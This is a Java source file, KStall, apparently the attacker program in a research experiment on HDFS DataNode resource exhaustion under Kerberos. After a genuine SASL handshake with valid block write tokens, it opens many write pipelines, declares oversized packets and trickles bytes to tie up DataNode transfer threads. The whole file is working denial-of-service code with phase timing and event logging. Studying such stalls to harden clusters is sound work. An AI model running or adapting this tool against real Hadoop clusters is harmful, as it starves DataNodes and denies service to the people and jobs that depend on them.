// C5 Kerberos arm (A7, 2026-12-09), attacker of arm K-ANY. A copy of stage 2's XceiverStall.java (design §2.5: N crafted
// write pipelines, each declaring an L-byte packet in its 6-byte prefix, then trickling) with ONLY the changes Kerberos needs
// (kerberos/C5/DESIGN.md §3): (1) the class name; (2) the user is whoever the JVM's Kerberos login is (UGI from the ticket
// cache named by KRB5CCNAME; run as alice), logged in the start event; (3) before writeBlock, every stream runs the stock
// client's SASL data-transfer handshake (SaslDataTransferClient.socketSend, as DataStreamer and the kit's BlockTokenCheck do)
// with the WRITE block token that addBlock returned for that stream's block, and the stream then uses the returned streams;
// the token's identifier (user, block, modes) and the handshake time are logged; a refused handshake is logged as
// sasl_fail and counted like a refused connect-ack ("sasl":"skipped" in the open event if the client did no handshake); (4) default --dir /user/<login short name>/c5. Everything else, incl. the
// event format, is stage 2's.
// Usage: java KStall --nn hdfs://H:8020 --n N --len L --gap 0.25 --hold 300 --post 5 --trickle 20 --recover 60
//        [--block 33554432] [--dir /user/alice/c5] [--histo-at K --histo-cmd CMD] --log stall.jsonl
// Phases: A = open streams until N or the first server-side close of a stream that sent its prefix;
//         P = hold `hold` s, trickle, open one new stream every `post` s (0 = none);
//         R = close all streams, wait `recover` s.
import java.io.*;
import java.net.*;
import java.nio.ByteBuffer;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.*;
import org.apache.hadoop.conf.Configuration;
import org.apache.hadoop.crypto.CryptoProtocolVersion;
import org.apache.hadoop.fs.*;
import org.apache.hadoop.fs.permission.FsPermission;
import org.apache.hadoop.hdfs.DistributedFileSystem;
import org.apache.hadoop.hdfs.protocol.*;
import org.apache.hadoop.hdfs.protocol.datatransfer.*;
import org.apache.hadoop.hdfs.protocol.datatransfer.sasl.*;
import org.apache.hadoop.hdfs.security.token.block.BlockTokenIdentifier;
import org.apache.hadoop.hdfs.DFSClient;
import org.apache.hadoop.security.UserGroupInformation;
import org.apache.hadoop.security.token.Token;
import org.apache.hadoop.hdfs.protocol.proto.DataTransferProtos.BlockOpResponseProto;
import org.apache.hadoop.hdfs.protocol.proto.DataTransferProtos.Status;
import org.apache.hadoop.hdfs.protocolPB.PBHelperClient;
import org.apache.hadoop.hdfs.server.datanode.CachingStrategy;
import org.apache.hadoop.io.EnumSetWritable;
import org.apache.hadoop.net.NetUtils;
import org.apache.hadoop.util.DataChecksum;

public class KStall {
  static PrintWriter LOG;
  static synchronized void log(String json) { LOG.println(json); LOG.flush(); }
  static double now() { return System.currentTimeMillis() / 1000.0; }
  static String q(String s) { return "\"" + String.valueOf(s).replace("\\", "\\\\").replace("\"", "'").replace("\n", " ") + "\""; }

  static class Stream {
    int i; Socket s; DataOutputStream out; InputStream in; boolean prefixSent;
    volatile boolean closed; volatile String closeHow; volatile double closeT;
  }
  static final List<Stream> streams = Collections.synchronizedList(new ArrayList<>());
  static final AtomicInteger serverClosedAfterPrefix = new AtomicInteger();
  static final AtomicInteger refusedBeforeAck = new AtomicInteger();
  static volatile boolean closing = false;
  static DFSClient DFS;
  static SaslDataTransferClient SASL;

  public static void main(String[] a) throws Exception {
    Map<String, String> o = new HashMap<>();
    for (int k = 0; k + 1 < a.length; k += 2) o.put(a[k].replaceFirst("^--", ""), a[k + 1]);
    String nn = o.get("nn");
    int n = Integer.parseInt(o.getOrDefault("n", "1"));
    long len = Long.parseLong(o.getOrDefault("len", "16777216"));
    double gap = Double.parseDouble(o.getOrDefault("gap", "0.25"));
    int hold = Integer.parseInt(o.getOrDefault("hold", "300"));
    double post = Double.parseDouble(o.getOrDefault("post", "5"));
    int trickle = Integer.parseInt(o.getOrDefault("trickle", "20"));
    int recover = Integer.parseInt(o.getOrDefault("recover", "60"));
    long blockSize = Long.parseLong(o.getOrDefault("block", "33554432"));
    String dir = o.get("dir");
    int histoAt = Integer.parseInt(o.getOrDefault("histo-at", "0"));
    String histoCmd = o.getOrDefault("histo-cmd", "");
    LOG = new PrintWriter(new FileWriter(o.get("log"), true));

    Configuration conf = new Configuration();
    conf.set("fs.defaultFS", nn);
    UserGroupInformation.setConfiguration(conf);
    UserGroupInformation ugi = UserGroupInformation.getCurrentUser();
    if (dir == null) dir = "/user/" + ugi.getShortUserName() + "/c5";
    DistributedFileSystem fs = (DistributedFileSystem) FileSystem.get(URI.create(nn), conf);
    DFS = fs.getClient();
    SASL = new SaslDataTransferClient(conf, DataTransferSaslUtil.getSaslPropertiesResolver(conf),
        TrustedChannelResolver.getInstance(conf));
    final ClientProtocol cp = fs.getClient().getNamenode();
    final String clientName = fs.getClient().getClientName();
    log("{\"ev\":\"start\",\"t\":" + now() + ",\"n\":" + n + ",\"len\":" + len + ",\"gap\":" + gap + ",\"hold\":" + hold
        + ",\"post\":" + post + ",\"trickle\":" + trickle + ",\"block\":" + blockSize + ",\"client\":" + q(clientName)
        + ",\"ugi\":" + q(ugi.toString()) + ",\"ugi_user\":" + q(ugi.getUserName()) + ",\"ugi_auth\":" + q(String.valueOf(ugi.getAuthenticationMethod()))
        + ",\"kerberos_creds\":" + ugi.hasKerberosCredentials() + ",\"security\":" + UserGroupInformation.isSecurityEnabled()
        + ",\"protection\":" + q(conf.get("dfs.data.transfer.protection")) + ",\"dir\":" + q(dir) + "}");

    ScheduledExecutorService ses = Executors.newScheduledThreadPool(2);
    ses.scheduleAtFixedRate(() -> {
      try { long t0 = System.nanoTime(); cp.renewLease(clientName, null);
        log("{\"ev\":\"lease\",\"t\":" + now() + ",\"ms\":" + (System.nanoTime() - t0) / 1000000 + "}");
      } catch (Throwable e) { log("{\"ev\":\"lease_fail\",\"t\":" + now() + ",\"err\":" + q(e.toString()) + "}"); }
    }, 20, 20, TimeUnit.SECONDS);
    if (trickle > 0) {
      ses.scheduleAtFixedRate(() -> {
        int ok = 0, fail = 0; double t0 = now();
        Stream[] arr; synchronized (streams) { arr = streams.toArray(new Stream[0]); }
        for (Stream st : arr) {
          if (st.closed || !st.prefixSent) continue;
          try { st.out.write(0); st.out.flush(); ok++; }
          catch (IOException e) { fail++; markClosed(st, "write:" + e.getClass().getSimpleName()); }
        }
        log("{\"ev\":\"trickle\",\"t\":" + t0 + ",\"ok\":" + ok + ",\"fail\":" + fail + "}");
      }, trickle, trickle, TimeUnit.SECONDS);
    }

    // Phase A
    String stop = "cap";
    int i = 0;
    for (i = 1; i <= n; i++) {
      if (serverClosedAfterPrefix.get() > 0) { stop = "server_close"; i--; break; }
      open(cp, clientName, dir, i, len, blockSize, "A");
      if (histoAt > 0 && i == histoAt) {
        double t0 = now();
        Process p = new ProcessBuilder("bash", "-c", histoCmd).inheritIO().start(); p.waitFor();
        log("{\"ev\":\"histo\",\"t\":" + t0 + ",\"i\":" + i + ",\"secs\":" + (now() - t0) + "}");
      }
      Thread.sleep((long) (gap * 1000));
    }
    if (i > n) i = n;
    // give a just-opened stream's close a moment to show
    Thread.sleep(1000);
    if (stop.equals("cap") && serverClosedAfterPrefix.get() > 0) stop = "server_close_after_cap";
    log("{\"ev\":\"phaseA_end\",\"t\":" + now() + ",\"sent\":" + i + ",\"stop\":" + q(stop) + ",\"open\":" + openCount()
        + ",\"closed_by_server\":" + serverClosedAfterPrefix.get() + ",\"refused_before_ack\":" + refusedBeforeAck.get() + "}");

    // Phase P
    double pEnd = now() + hold; int j = i;
    double nextPost = post > 0 ? now() + post : Double.MAX_VALUE;
    while (now() < pEnd) {
      if (now() >= nextPost) { j++; open(cp, clientName, dir, j, len, blockSize, "P"); nextPost += post; }
      Thread.sleep(200);
    }
    log("{\"ev\":\"phaseP_end\",\"t\":" + now() + ",\"opened_total\":" + j + ",\"open\":" + openCount()
        + ",\"closed_by_server\":" + serverClosedAfterPrefix.get() + ",\"refused_before_ack\":" + refusedBeforeAck.get() + "}");

    // Phase R
    closing = true;
    ses.shutdownNow();
    Stream[] arr; synchronized (streams) { arr = streams.toArray(new Stream[0]); }
    for (Stream st : arr) try { st.s.close(); } catch (IOException e) { }
    log("{\"ev\":\"phaseR_closed\",\"t\":" + now() + ",\"n\":" + arr.length + "}");
    Thread.sleep(recover * 1000L);
    log("{\"ev\":\"end\",\"t\":" + now() + ",\"sent\":" + i + ",\"opened_total\":" + j + ",\"closed_by_server\":"
        + serverClosedAfterPrefix.get() + ",\"refused_before_ack\":" + refusedBeforeAck.get() + ",\"stop_reason\":" + q(stop) + "}");
    System.out.println("sent=" + i + " opened_total=" + j + " closed_by_server=" + serverClosedAfterPrefix.get()
        + " refused_before_ack=" + refusedBeforeAck.get() + " stop=" + stop);
    System.exit(0);
  }

  static int openCount() { int c = 0; synchronized (streams) { for (Stream s : streams) if (!s.closed && s.prefixSent) c++; } return c; }

  static void markClosed(Stream st, String how) {
    synchronized (st) {
      if (st.closed) return;
      st.closed = true; st.closeHow = how; st.closeT = now();
    }
    if (closing) return;
    if (st.prefixSent) serverClosedAfterPrefix.incrementAndGet();
    log("{\"ev\":\"server_close\",\"t\":" + st.closeT + ",\"i\":" + st.i + ",\"after_prefix\":" + st.prefixSent
        + ",\"port\":" + (st.s == null ? -1 : st.s.getLocalPort()) + ",\"how\":" + q(how) + "}");
  }

  static void open(ClientProtocol cp, String clientName, String dir, int i, long len, long blockSize, String phase) {
    Stream st = new Stream(); st.i = i;
    String src = dir + "/f" + i;
    double t0 = now();
    long tc = 0, ta = 0;
    try {
      HdfsFileStatus stat = cp.create(src, new FsPermission((short) 0644), clientName,
          new EnumSetWritable<>(EnumSet.of(CreateFlag.CREATE)), true, (short) 1, blockSize,
          CryptoProtocolVersion.supported(), null, null);
      tc = System.currentTimeMillis();
      LocatedBlock lb = cp.addBlock(src, clientName, null, null, stat.getFileId(), null, null);
      ta = System.currentTimeMillis();
      DatanodeInfo[] locs = lb.getLocations();
      StorageType[] types = lb.getStorageTypes();
      String[] ids = lb.getStorageIDs();
      ExtendedBlock blk = new ExtendedBlock(lb.getBlock());
      blk.setNumBytes(blockSize);
      Socket s = new Socket();
      st.s = s;
      s.connect(NetUtils.createSocketAddr(locs[0].getXferAddr()), 10000);
      s.setTcpNoDelay(true);
      s.setSoTimeout(60000);
      // Kerberos: SASL data-transfer handshake with this block's WRITE token (stock client), then the returned streams
      Token<BlockTokenIdentifier> tok = lb.getBlockToken();
      BlockTokenIdentifier tid = new BlockTokenIdentifier();
      tid.readFields(new DataInputStream(new ByteArrayInputStream(tok.getIdentifier())));
      String tokInfo = ",\"tok_user\":" + q(tid.getUserId()) + ",\"tok_blk\":" + tid.getBlockId() + ",\"tok_modes\":"
          + q(String.valueOf(tid.getAccessModes())) + ",\"tok_bpid\":" + q(tid.getBlockPoolId()) + ",\"tok_kind\":" + q(String.valueOf(tok.getKind()));
      long ts0 = System.nanoTime();
      IOStreamPair sp;
      try {
        sp = SASL.socketSend(s, s.getOutputStream(), s.getInputStream(), DFS, tok, locs[0]);
      } catch (IOException e) {
        refusedBeforeAck.incrementAndGet();
        st.closed = true;
        log("{\"ev\":\"sasl_fail\",\"t\":" + now() + ",\"i\":" + i + ",\"phase\":" + q(phase) + ",\"port\":" + s.getLocalPort()
            + tokInfo + ",\"err\":" + q(e.toString()) + "}");
        try { s.close(); } catch (IOException e2) { }
        return;
      }
      long saslMs = (System.nanoTime() - ts0) / 1000000;
      st.out = new DataOutputStream(new BufferedOutputStream(sp.out, 512));
      st.in = sp.in;
      new Sender(st.out).writeBlock(blk, types[0], lb.getBlockToken(), clientName, locs, types, null,
          BlockConstructionStage.PIPELINE_SETUP_CREATE, 1, 0, 0, 0,
          DataChecksum.newDataChecksum(DataChecksum.Type.CRC32C, 512), CachingStrategy.newDefaultStrategy(),
          false, false, null, ids[0], ids);
      st.out.flush();
      BlockOpResponseProto resp;
      try {
        resp = BlockOpResponseProto.parseFrom(PBHelperClient.vintPrefixed(st.in));
      } catch (IOException e) {
        refusedBeforeAck.incrementAndGet();
        st.closed = true;
        log("{\"ev\":\"ack_fail\",\"t\":" + now() + ",\"i\":" + i + ",\"phase\":" + q(phase) + ",\"port\":" + s.getLocalPort()
            + ",\"err\":" + q(e.toString()) + "}");
        try { s.close(); } catch (IOException e2) { }
        return;
      }
      double tAck = now();
      if (resp.getStatus() != Status.SUCCESS) {
        refusedBeforeAck.incrementAndGet();
        st.closed = true;
        log("{\"ev\":\"ack_status\",\"t\":" + tAck + ",\"i\":" + i + ",\"status\":" + q(resp.getStatus().name()) + "}");
        s.close(); return;
      }
      ByteBuffer pre = ByteBuffer.allocate(6);
      pre.putInt((int) (len - 25)); pre.putShort((short) 25);
      st.out.write(pre.array()); st.out.flush();
      st.prefixSent = true;
      s.setSoTimeout(0);
      streams.add(st);
      log("{\"ev\":\"open\",\"t\":" + t0 + ",\"i\":" + i + ",\"phase\":" + q(phase) + ",\"blk\":" + lb.getBlock().getBlockId()
          + ",\"port\":" + s.getLocalPort() + ",\"create_ms\":" + (tc - (long) (t0 * 1000)) + ",\"addblock_ms\":" + (ta - tc)
          + ",\"ack_ms\":" + (long) ((tAck - ta / 1000.0) * 1000) + ",\"prefix_t\":" + now() + ",\"sasl_ms\":" + saslMs
          + ",\"sasl\":" + (sp.in != s.getInputStream() || sp.out != s.getOutputStream() ? "\"handshake\"" : "\"skipped\"") + tokInfo + "}");
      Thread r = new Thread(() -> {
        byte[] b = new byte[64];
        try {
          while (true) {
            int c = st.in.read(b);
            if (c < 0) { markClosed(st, "eof"); return; }
            log("{\"ev\":\"bytes_from_server\",\"t\":" + now() + ",\"i\":" + st.i + ",\"n\":" + c + "}");
          }
        } catch (IOException e) { markClosed(st, "read:" + e.getClass().getSimpleName() + ":" + e.getMessage()); }
      }, "reader-" + i);
      r.setDaemon(true); r.start();
    } catch (Throwable e) {
      if (!st.prefixSent) refusedBeforeAck.incrementAndGet();
      log("{\"ev\":\"open_fail\",\"t\":" + now() + ",\"i\":" + i + ",\"phase\":" + q(phase) + ",\"err\":" + q(e.toString()) + "}");
      if (st.s != null) try { st.s.close(); } catch (IOException e2) { }
    }
  }
}
